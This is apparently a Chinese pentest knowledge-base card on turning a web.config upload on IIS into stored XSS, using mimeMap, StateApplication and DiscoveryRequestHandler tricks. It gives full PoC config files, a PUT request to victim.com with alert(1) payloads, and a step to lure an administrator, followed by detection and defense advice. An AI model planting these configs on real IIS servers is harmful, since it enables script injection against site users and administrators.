---
id: web-dotnet-iis-webconfig-stored-xss-mimemap-stateapplication-discovery
title: web.config 上传后造存储型 XSS：mimeMap 把 .txt 当 text/html、StateApplication 处理器缓存 PUT 的 HTML、DiscoveryRequestHandler 把 .config 当 XML 输出 <script>
type: scenario
domain: web
path: web/dotnet/iis
technique: webconfig-stored-xss-mimemap-stateapplication-discovery-handler
tags:
- iis
- dotnet
- webconfig
- xss
- stored-xss
- mimemap
- handler
- file-upload
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: verifier-V1283
  verified_at: '2026-12-15T03:35:38+08:00'
  notes: 已对照 content.md 核对：2.3 节 mimeMap .txt→text/html、StateApplication 处理器 PUT Http_Timeout:525600/DELETE 及 Web.config/payload1 等变体、DiscoveryRequestHandler 与 test.config XML、DynamicDiscoveryDocument 不可用说明均一致；已修正正文一处错字（上传播放→当能上传）；未本机复现。
url: /docs/web/dotnet/iis/web-dotnet-iis-webconfig-stored-xss-mimemap-stateapplication-discovery/
draft: false
kb_aliases:
- web.config 存储型 XSS
- mimeMap .txt text/html
- StateApplication handler XSS
- DiscoveryRequestHandler XSS
- web.config XSS
- Http_Timeout PUT web.config
---

## 一句话结论

当能上传 `web.config` 但其它命令执行路径不可用时，可用 web.config 制造存储型 XSS：`mimeMap` 把 `.txt` 改成 `text/html`；或把 `*.config` 交给内部处理器 `System.Web.SessionState.StateApplication`，用带 `Http_Timeout` 的 PUT 把 HTML 缓存进“文件响应”，GET 同路径回显；或把 `.config` 交给 `System.Web.Services.Discovery.DiscoveryRequestHandler`，让含 `<script>` 的 XML 以 XML 响应执行。

## 原理

- **mimeMap**：`<system.webServer><staticContent><remove fileExtension=".txt"/><mimeMap fileExtension=".txt" mimeType="text/html"/></staticContent></system.webServer>` —— 让原本下载/文本显示的 `.txt`（或其它上传的文本）被浏览器按 HTML 渲染，用户访问即执行其中 HTML/JS，构成存储型 XSS。
- **StateApplication 处理器（2.3.1）**：`System.Web.SessionState.StateApplication` 是 `System.Web` 内的内部类，用于缓存，不应被用户代码直接调用；把它注册为 `*.config` 的处理器后（`<add name="web_config" path="*.config" verb="*" type="System.Web.SessionState.StateApplication,System.Web, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b03f5f7f11d50a3a" resourceType="File" requireAccess="Script" />`，并移除 `web.config` 隐藏段与 `.config` 扩展名限制），可以向该目录的 `web.config` 发 `PUT` 写入任意文本（带 `Http_Timeout: 525600` 让缓存保持最大 525600 分钟），再 `GET` 同 URL 取回该内容（被当作响应体）→ 执行的 HTML/JS；`DELETE` 可删。`Web.config/payload1`、`Web.config\payload1`、`Web.config?payload2` 等不同 URL 形式可在同名处理器下存多份 payload。
- **DiscoveryRequestHandler（2.3.2）**：`System.Web.Services.Discovery.DiscoveryRequestHandler`（`System.Web.Services` 命名空间）用于提供 XML（.disco）文件。把 `test.config` 的处理器设为它，并放一个含 `<script xmlns="http://www.w3.org/1999/xhtml">alert(1)</script>` 的 `test.config`，访问即从 XML 响应执行 JS。注意 `DynamicDiscoveryDocument` 类型（`<dynamicDiscovery xmlns="urn:schemas-dynamicdiscovery:disco.2000-03-17">`）会搜索目录，不能用于 XSS。
- 为什么可用：web.config 可写即能改变目录内“某扩展名交给哪个处理器/什么 mime”，把静态文件变成可执行 XSS 的响应。

## 触发条件

- 能上传/写入 `web.config` 到 IIS 子目录/虚拟目录（或应用目录），`handlers`/`staticContent` 节未被锁定。
- 目录内可上传/存在 `.txt`（mimeMap 变体）或同目录可写 `test.config`（Discovery 变体）；StateApplication 变体需要该目录 HTML 相关请求能到达处理。
- 受害者（如管理员）访问对应 URL。

## 利用步骤

1. 上传基础 web.config（把 `*.config` 或 `test.config` 映射到目标处理器、移除 `web.config` 隐藏段与 `.config` 扩展名限制）。
2. mimeMap：在 web.config 的 staticContent 添加 `<remove fileExtension=".txt"/><mimeMap fileExtension=".txt" mimeType="text/html"/>`，让 .txt 以 HTML 渲染，上传含 `<script>` 的文本文件并访问。
3. StateApplication：注册 `StateApplication` 处理器后，`PUT /<dir>/userfiles/web.config`（`Http_Timeout: 525600`、body 为 `<script>alert(1)</script>`），再 `GET` 同 URL；用 `DELETE` 删除；用不同 URL 后缀/查询可存多个 payload。
4. Discovery：注册 `DiscoveryRequestHandler` 处理 `test.config`，上传 `<?xml version="1.0" ?><script xmlns="http://www.w3.org/1999/xhtml">alert(1)</script>` 后访问。
5. 诱导管理员访问对应 URL。

## PoC

```xml
<!-- mimeMap：.txt 当 text/html -->
<configuration>
  <system.webServer>
    <staticContent>
      <remove fileExtension=".txt" />
      <mimeMap fileExtension=".txt" mimeType="text/html" />
    </staticContent>
  </system.webServer>
</configuration>
```

```xml
<!-- StateApplication：path="*.config" 交给 StateApplication -->
<system.webServer>
  <handlers>
    <add name="web_config" path="*.config" verb="*" type="System.Web.SessionState.StateApplication,System.Web, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b03f5f7f11d50a3a" resourceType="File" requireAccess="Script" />
  </handlers>
  <security>
    <requestFiltering>
      <hiddenSegments><remove segment="web.config" /></hiddenSegments>
      <fileExtensions><remove fileExtension=".config" /></fileExtensions>
    </requestFiltering>
  </security>
</system.webServer>
```

```http
PUT /testwebconfig/userfiles/web.config HTTP/1.1
Host: victim.com
Http_Timeout: 525600
Content-Length: 25

<script>alert(1)</script>

# 读取：GET http://victim.com/testwebconfig/userfiles/web.config
# 删除：DELETE /testwebconfig/userfiles/web.config
# 多份：Web.config/payload1、Web.config\payload1、Web.config?payload2
```

```xml
<!-- DiscoveryRequestHandler：test.config 作为 XML 输出 -->
<system.webServer>
  <handlers>
    <add name="web_config" path="test.config" verb="*" type="System.Web.Services.Discovery.DiscoveryRequestHandler,System.Web.Services, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b03f5f7f11d50a3a" resourceType="File" requireAccess="Script" />
  </handlers>
  <security>
    <requestFiltering>
      <hiddenSegments><remove segment="web.config" /></hiddenSegments>
      <fileExtensions><remove fileExtension=".config" /></fileExtensions>
    </requestFiltering>
  </security>
</system.webServer>
```

```xml
<!-- test.config -->
<?xml version="1.0" ?>
<script xmlns="http://www.w3.org/1999/xhtml">alert(1)</script>
```

未在本机复现。

## 变体与关联

- 其他 web.config 上传利用：[[web-dotnet-iis-webconfig-handler-self-execution]]、[[web-dotnet-iis-webconfig-compileroptions-resource-out-webshell-filesteal]]、[[web-dotnet-iis-webconfig-wsdlhelpgenerator-asmx-remap-takeover]]、[[web-dotnet-iis-webconfig-aspnetcoremodule-processpath-command]]、[[web-dotnet-iis-webconfig-client-services-json-appservice-deserialization]]。
- 变体：mimeMap 换成其它扩展名；StateApplication 的 PUT 已被存储后可持续回显 XSS。
- 关联：普通存储型 XSS 卡（web/generic/xss）。

## 检测与防御

- 锁 `handlers`/`staticContent` 节；禁止上传目录写 web.config；禁止上传 `.config`。
- 监控 web.config 中 `mimeMap` 修改、`StateApplication`/`DiscoveryRequestHandler` 等异常 handler。
- 清理上传目录可访问的 .config/.txt；对敏感 handler 的 PUT/DELETE 请求告警。
- 保持 Web 应用不在可写目录内；启用 CSP。
